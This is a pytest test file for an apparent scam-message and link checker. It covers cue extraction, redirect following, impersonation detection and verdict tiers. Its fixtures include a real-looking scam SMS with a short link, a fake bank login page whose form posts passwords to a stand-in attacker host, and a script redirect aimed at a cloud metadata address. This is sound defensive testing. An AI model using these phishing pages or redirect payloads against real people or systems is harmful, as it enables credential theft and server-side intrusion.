"""Detection rules added after a real scam came back as only "be careful": wording, page content and the verdict."""

from __future__ import annotations

import json
import re
import shutil
import sqlite3
import subprocess
from datetime import datetime, timedelta, timezone
from pathlib import Path
from typing import Any

import httpx
import pytest
from fastapi.testclient import TestClient

from app import link_sandbox, service
from app.extract import extract_cues, extract_indicators
from app.link_sandbox import analyze_link_in_sandbox, extract_link_targets_from_record
from app.lookups import LookupService
from app.models import Cue, MessageRecord
from app.sandbox_worker import _single_hop_request, inspect_url_isolated, parse_html_signals
from app.storage import ClueStore
from tests.test_audit_fixes import _app

SCAM_TEXT = (
    "Dear Client Trade Confirmation Details of A/c 91**39013 FA Bal: Rs.352,014 Can Apply for Transfer to Your A/c "
    "via UPI, Click Here: cutt.ly/rySWzzVW Regards HTPL\n\nSender can't accept replies. Contact them directly."
)


# ── Wording ───────────────────────────────────────────────────────────────────


class FakeAI:
    def __init__(self, *answers: Any) -> None:
        self.answers = [a if isinstance(a, str) else json.dumps(a) for a in answers]
        self.calls: list[dict[str, Any]] = []

    def chat_completion(self, messages: list[dict[str, str]], **options: Any) -> dict[str, Any]:
        self.calls.append({"text": messages[1]["content"], "system": messages[0]["content"], **options})
        return {"content": self.answers[min(len(self.calls), len(self.answers)) - 1]}


def _cue(kind: str, quote: str) -> dict[str, Any]:
    return {"type": kind, "quote": quote, "target": None}


def test_the_phones_own_no_reply_notice_never_reaches_the_ai() -> None:
    ai = FakeAI({"ordinary": False, "cues": [_cue("impersonation", "Dear Client Trade Confirmation")]})
    cues = extract_cues(SCAM_TEXT, ai, use_cache=False)  # type: ignore[arg-type]
    assert "accept replies" not in ai.calls[0]["text"] and "cutt.ly/rySWzzVW" in ai.calls[0]["text"]
    assert [c.type for c in cues] == ["impersonation"]


def test_an_everyday_message_has_no_warning_signs() -> None:
    ai = FakeAI({"ordinary": True, "cues": [_cue("secrecy", "Do not share it")]})
    assert extract_cues("123456 is your OTP. Do not share it with anyone.", ai, use_cache=False) == []  # type: ignore[arg-type]


def test_an_answer_lost_to_long_thinking_is_asked_again_without_it() -> None:
    ai = FakeAI("", {"ordinary": False, "cues": [_cue("threat", "account blocked")]})
    assert len(extract_cues("Your account blocked today, call now", ai, use_cache=False)) == 1  # type: ignore[arg-type]
    assert [c["reasoning_effort"] for c in ai.calls] == ["low", "none"]


def test_a_shortener_is_not_listed_as_a_second_link() -> None:
    record = MessageRecord(id="U-1", source_type="text", text=SCAM_TEXT, indicators=extract_indicators(SCAM_TEXT))
    assert extract_link_targets_from_record(record) == ["https://cutt.ly/rySWzzVW"]


# ── Reading the page ──────────────────────────────────────────────────────────


def _site(pages: dict[str, str]) -> Any:
    def fetch(url: str, **options: Any) -> tuple[int, dict[str, str], bytes]:
        if url not in pages:
            return _single_hop_request(url, timeout=1)
        return 200, {"content-type": "text/html"}, pages[url].encode()

    return fetch


@pytest.mark.parametrize(
    "page",
    [
        '<meta http-equiv="refresh" content="0; url=https://b.example/pay">',
        '<script>window.location.href = "https://b.example/pay";</script>Please wait',
        "<script>location.replace('https:\\/\\/b.example\\/pay')</script>",
        '<script>top.location="//b.example/pay"</script>',
    ],
)
def test_pages_that_send_people_on_are_followed(page: str) -> None:
    pages = {"https://a.example/": page, "https://b.example/pay": "<title>Pay</title><input type=password>"}
    result = inspect_url_isolated("https://a.example/", requester=_site(pages))
    assert result["final_url"] == "https://b.example/pay" and result["signals"]["has_password_field"]
    assert [hop["url"] for hop in result["redirect_chain"]] == list(pages)


def test_a_page_cannot_send_the_opener_to_a_private_address() -> None:
    pages = {"https://a.example/": '<script>location.href="http://169.254.169.254/latest"</script>'}
    result = inspect_url_isolated("https://a.example/", requester=_site(pages))
    assert result["reachable"] is False and "private" in result["blocked_reason"] and result["signals"] == {}


def test_a_page_that_keeps_reloading_itself_ends() -> None:
    pages = {
        "https://a.example/1": '<meta http-equiv=refresh content="0;url=/2">',
        "https://a.example/2": '<meta http-equiv=refresh content="0;url=/1">',
    }
    assert len(inspect_url_isolated("https://a.example/1", requester=_site(pages))["redirect_chain"]) == 5


def test_a_normal_page_with_a_script_link_stays_where_it_is() -> None:
    text = "Read the latest news from around the country. " * 10
    page = f'<p>{text}</p><script>function go() {{ location.href = "/login" }}</script>'
    assert parse_html_signals(page, "https://news.example/")["next_url"] is None
    assert parse_html_signals('<meta http-equiv=refresh content="600">hello', "https://news.example/")["next_url"] is None


# ── What the page and the site add to the result ──────────────────────────────


class Lookups:
    allow_live = False

    def __init__(self, age: int | None) -> None:
        self.age = age

    def rdap_lookup(self, domain: str, **_: Any) -> dict[str, Any]:
        if self.age is None:
            return {}
        return {"registered_at": (datetime.now(timezone.utc) - timedelta(days=self.age, hours=1)).isoformat()}

    def cert_lookup(self, domain: str, **_: Any) -> dict[str, Any]:
        return {}

    def feed_check(self, domain: str) -> dict[str, Any]:
        return {}

    def web_reports(self, domain: str, **_: Any) -> list[dict[str, str]]:
        return []


def _check(
    page: str, *, start: str = "https://acme-portal.in/", end: str | None = None, age: int | None = 2000,
    status: int = 200, cues: list[str] | None = None, ai: Any = None,
) -> Any:
    end = end or start
    result = {
        "executed": True, "reachable": True, "status_code": status, "final_url": end,
        "redirect_chain": [{"hop": 0, "url": start}, {"hop": 1, "url": end}], "signals": parse_html_signals(page, end),
    }
    return analyze_link_in_sandbox(
        start, lookup_service=Lookups(age), active_sandbox=True, active_runner=lambda *_, **__: result,  # type: ignore[arg-type]
        allow_live_passive=False, message_context_cues=cues, sarvam_client=ai, use_cache=False,
    )


def test_the_reported_scam_is_high_risk_even_when_its_page_is_blank() -> None:
    blank = '<div id="app"></div><script src="/main.js"></script>'
    result = _check(blank, start="https://cutt.ly/rySWzzVW", end="https://v6123.com/", age=51, cues=["impersonation"])
    assert result.risk_level == "high" and result.final_domain_defanged == "v6123[.]com"
    assert "stays blank" in result.page_note
    assert any("only 51 days old" in flag for flag in result.red_flags)


def test_a_short_link_to_an_established_site_or_in_an_everyday_message_is_not_high_risk() -> None:
    page = "<title>Acme</title><p>Our winter catalogue is out.</p>"
    assert _check(page, start="https://bit.ly/3abc", end="https://acme.in/", age=3000, cues=["reward"]).risk_level == "medium"
    assert _check(page, start="https://bit.ly/3abc", end="https://acme.in/", age=60).risk_level == "medium"


def test_a_page_posing_as_a_bank_is_caught_even_when_its_address_looks_harmless() -> None:
    page = '<title>HDFC Bank NetBanking</title><form action="https://collect.evil.top/x"><input type=password></form>'
    result = _check(page, age=20)
    assert result.risk_level == "high" and result.impersonated_brand == "HDFC Bank"
    assert any("not HDFC Bank's website" in f for f in result.red_flags)
    assert any("another website (collect[.]evil[.]top)" in f for f in result.red_flags)


@pytest.mark.parametrize(
    ("page", "link", "age"),
    [
        ("<title>HDFC Bank cuts loan rates | Daily News</title><p>The bank said on Friday.</p>", "https://dailynews.in/a", 4000),
        ("<title>Amazon.in: Sign in</title><input type=password>", "https://www.amazon.in/ap/signin", 7000),
        ("<title>HDFC Bank</title><input type=password>", "https://netbanking.hdfcbank.com/", 9000),
    ],
)
def test_naming_a_bank_is_not_posing_as_one(page: str, link: str, age: int) -> None:
    result = _check(page, start=link, age=age)
    assert result.risk_level != "high" and not any("calls itself" in f for f in result.red_flags)


def _own_page() -> str:
    return Path("web/index.html").read_text(encoding="utf-8")


@pytest.mark.parametrize("age", [60, 2000, None])
def test_a_genuine_site_with_a_login_box_is_not_risky(age: int | None) -> None:
    """ClueHunter's own page was reported as "some risk" because it has a password box."""
    result = _check(_own_page(), start="https://checker.acme.wiki/", age=age)
    assert result.risk_level == "low" and result.form_flags == ["Password login form"]


def test_the_ai_needs_a_named_reason_to_raise_the_risk() -> None:
    answer = {
        "risk_level": "medium", "verdict_title": "New site with a login", "recommended_action": "Close the page now.",
        "plain_summary": "This may be trying to steal your password.", "page_summary": "A tool that checks messages.",
    }
    for signs, brand, expected in (
        ([], None, "low"),
        (["it is new"], None, "low"),
        (["poses_as_organisation"], None, "low"),  # as whom?
        (["poses_as_organisation"], "Acme Portal", "low"),  # its own name, on acme-portal.in
        (["asks_for_otp_pin_or_card"], None, "low"),  # it only has a login box
        (["poses_as_organisation"], "Netflix", "medium"),
        (["asks_for_payment"], None, "medium"),
    ):
        ai = FakeAI(answer | {"warning_signs": signs, "impersonated_brand": brand})
        result = _check(_own_page(), age=51, ai=ai)
        assert result.risk_level == expected and result.page_summary == "A tool that checks messages."
        assert ("steal" in result.plain_summary) == (expected == "medium")


def test_a_short_link_that_was_followed_to_an_old_harmless_site_is_fine() -> None:
    result = _check("<title>Acme</title><p>Our winter catalogue.</p>", start="https://bit.ly/3abc", end="https://acme.in/", age=3000)
    assert result.risk_level == "low" and result.final_domain_defanged == "acme[.]in"
    assert not any("hides the real destination" in flag for flag in result.red_flags)


def test_a_sites_own_subdomains_are_not_other_websites_on_its_certificate() -> None:
    """zerodha.com was "some risk" because its certificates also name streak.zerodha.com and others."""

    class Certificates(Lookups):
        names: list[str] = []

        def cert_lookup(self, domain: str, **_: Any) -> dict[str, Any]:
            return {"certificates": [{"san_domains": self.names}]}

    def flags(*names: str) -> list[str]:
        lookups = Certificates(4000)
        lookups.names = ["acme.in", *names]
        return analyze_link_in_sandbox("https://acme.in/", lookup_service=lookups, allow_live_passive=False).red_flags  # type: ignore[arg-type]

    assert flags("mail.acme.in", "shop.acme.in", "a.b.acme.in") == []
    assert any("shared with 2 other websites" in f for f in flags("evil-one.in", "www.evil-one.in", "evil-two.in"))


def test_an_old_shop_may_take_cards_but_a_new_site_may_not() -> None:
    page = "<title>Checkout</title><form><input type=password><input name=card_number></form>"
    assert _check(page, age=3000).risk_level == "low"
    assert _check(page, age=40).risk_level == "high"
    assert _check(page, age=3000, cues=["impersonation"]).risk_level == "medium"


def test_the_age_of_a_subdomain_comes_from_the_domain_somebody_registered(tmp_path: Path) -> None:
    asked: list[str] = []

    def registry(request: httpx.Request) -> httpx.Response:
        asked.append(request.url.path)
        return httpx.Response(200, json={"events": [{"eventAction": "registration", "eventDate": "2026-12-01T00:00:00Z"}]})

    lookups = LookupService(
        allow_live=True, cache_dir=tmp_path, http_client=httpx.Client(transport=httpx.MockTransport(registry))
    )
    for host in ("login.secure.newscam.xyz", "a.shop.co.in", "fake-bank.vercel.app"):
        assert lookups.rdap_lookup(host)["domain"] == host
    assert asked == ["/domain/newscam.xyz", "/domain/shop.co.in", "/domain/fake-bank.vercel.app"]


def test_an_error_page_is_not_read_as_the_websites_own_page() -> None:
    result = _check("<title>Just a moment...</title><input type=password>", status=403)
    assert result.page_title is None and result.form_flags == [] and "error 403" in result.page_note


def test_the_ai_reads_the_page_and_says_what_is_on_it_but_cannot_be_talked_down() -> None:
    answer = {
        "risk_level": "high", "verdict_title": "Fake trading withdrawal page",
        "plain_summary": "This page promises a trading balance and asks for a fee to release it.",
        "page_summary": "Says you have Rs 3,52,014 to withdraw and asks for a UPI PIN.",
        "warning_signs": ["promises_money", "asks_for_payment"], "key_findings": [],
        "recommended_action": "Do not open this link or pay anything.",
    }
    page = "<title>Withdraw</title><p>Balance Rs 3,52,014. Pay the release fee to withdraw today.</p>"
    ai = FakeAI(answer)
    result = _check(page, ai=ai)
    assert "Pay the release fee" in ai.calls[0]["text"] and "judge the page itself" in ai.calls[0]["system"]
    assert result.risk_level == "high" and result.page_summary.startswith("Says you have Rs 3,52,014")

    fooled = FakeAI(answer | {"risk_level": "low", "page_summary": "This is the official bank website."})
    posing = _check("<title>HDFC Bank</title><p>Official site.</p><input type=password>", age=10, ai=fooled)
    assert posing.risk_level == "high" and posing.page_summary is None


# ── Results saved under older rules ───────────────────────────────────────────


def test_results_saved_under_older_rules_are_checked_again(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    app = _app(tmp_path, store=ClueStore(tmp_path / "a.db"))
    client = TestClient(app, headers={"X-Device-ID": "device_detect_00001"})
    body = {"consent": "true", "source_type": "text", "text": "Your account is blocked, call the officer now to fix it"}
    calls: list[str] = []

    def fake_cues(text: str, *_: Any, **__: Any) -> list[Cue]:
        calls.append(text)
        return [Cue(type="threat", quote="Your account is blocked")]

    monkeypatch.setattr(service, "extract_cues", fake_cues)
    first = client.post("/api/analyze", data=body).json()
    assert client.post("/api/analyze", data=body).json()["dedup_hit"] is True and len(calls) == 1

    with sqlite3.connect(app.state.service.store.db_path) as db:
        db.execute("UPDATE messages SET cue_rules = 1 WHERE id = ?", (first["record"]["id"],))
    again = client.post("/api/analyze", data=body).json()
    assert again["record"]["id"] == first["record"]["id"] and len(calls) == 2
    assert client.post("/api/analyze", data=body).json()["dedup_hit"] is True and len(calls) == 2


def test_a_link_saved_under_older_rules_is_checked_again(tmp_path: Path) -> None:
    svc = _app(tmp_path).state.service
    assert svc._needs_recheck({"risk_level": "low"}) is True  # noqa: SLF001
    assert svc._needs_recheck({"rules_version": link_sandbox.RULES_VERSION}) is False  # noqa: SLF001
    assert svc._needs_recheck({"fixture": True}) is False  # noqa: SLF001


def test_an_existing_database_gets_the_new_column_and_corrected_demo_signs(tmp_path: Path) -> None:
    store = _app(tmp_path, store=ClueStore(tmp_path / "a.db")).state.service.store
    shipped = store.get_record("S-008")
    store.save_record(shipped.model_copy(update={"cues": [Cue(type="threat", quote="debited")]}), submission_count=7)
    with sqlite3.connect(store.db_path) as db:
        db.execute("ALTER TABLE messages DROP COLUMN cue_rules")
    reopened = _app(tmp_path, store=ClueStore(store.db_path)).state.service.store
    assert reopened.get_record("S-008").cues == shipped.cues
    assert reopened.get_record_meta("S-008")["submission_count"] == 7


@pytest.mark.skipif(shutil.which("node") is None, reason="needs Node.js")
def test_people_are_told_what_is_on_the_page() -> None:
    source = Path("web/app.js").read_text(encoding="utf-8")
    functions = "\n".join(
        re.search(rf"^  function {name}\(.*?^  }}$", source, re.S | re.M).group(0)  # type: ignore[union-attr]
        for name in ("buildLinkFacts", "plural")
    )
    links = [{"page_summary": "Asks for a UPI PIN."}, {"page_note": "The page did not load."}, {"page_title": "Shop"}]
    script = f"{functions}\nconsole.log(JSON.stringify({json.dumps(links)}.map(buildLinkFacts)))"
    out = json.loads(subprocess.run(["node", "-e", script], capture_output=True, text=True, check=True, timeout=20).stdout)
    assert "What the page shows: Asks for a UPI PIN." in out[0]
    assert "The page did not load." in out[1] and 'titled "Shop"' in out[2]


# ── The verdict people see ────────────────────────────────────────────────────


@pytest.mark.skipif(shutil.which("node") is None, reason="needs Node.js")
def test_verdict_is_red_for_a_clear_scam_without_a_link_and_amber_for_one_or_two_signs() -> None:
    source = Path("web/app.js").read_text(encoding="utf-8")
    functions = "\n".join(
        re.search(rf"^  function {name}\(.*?^  }}$", source, re.S | re.M).group(0)  # type: ignore[union-attr]
        for name in ("soundsLikeScam", "verdictFor", "plural")
    )
    cases = [
        ["impersonation", "threat", "secrecy", "payment_request"], ["payment_request", "reward"],
        ["threat", "urgency"], ["payment_request"], [],
    ]
    script = f"""{functions}
    const state = {{ fullGraph: null }};
    console.log(JSON.stringify({json.dumps(cases)}.map((types) => verdictFor(
      {{ cues: types.map((type) => ({{ type }})), edges: [], link_analyses: [] }}).tier)));"""
    out = subprocess.run(["node", "-e", script], capture_output=True, text=True, check=True, timeout=20).stdout
    assert json.loads(out) == ["danger", "danger", "caution", "caution", "safe"]
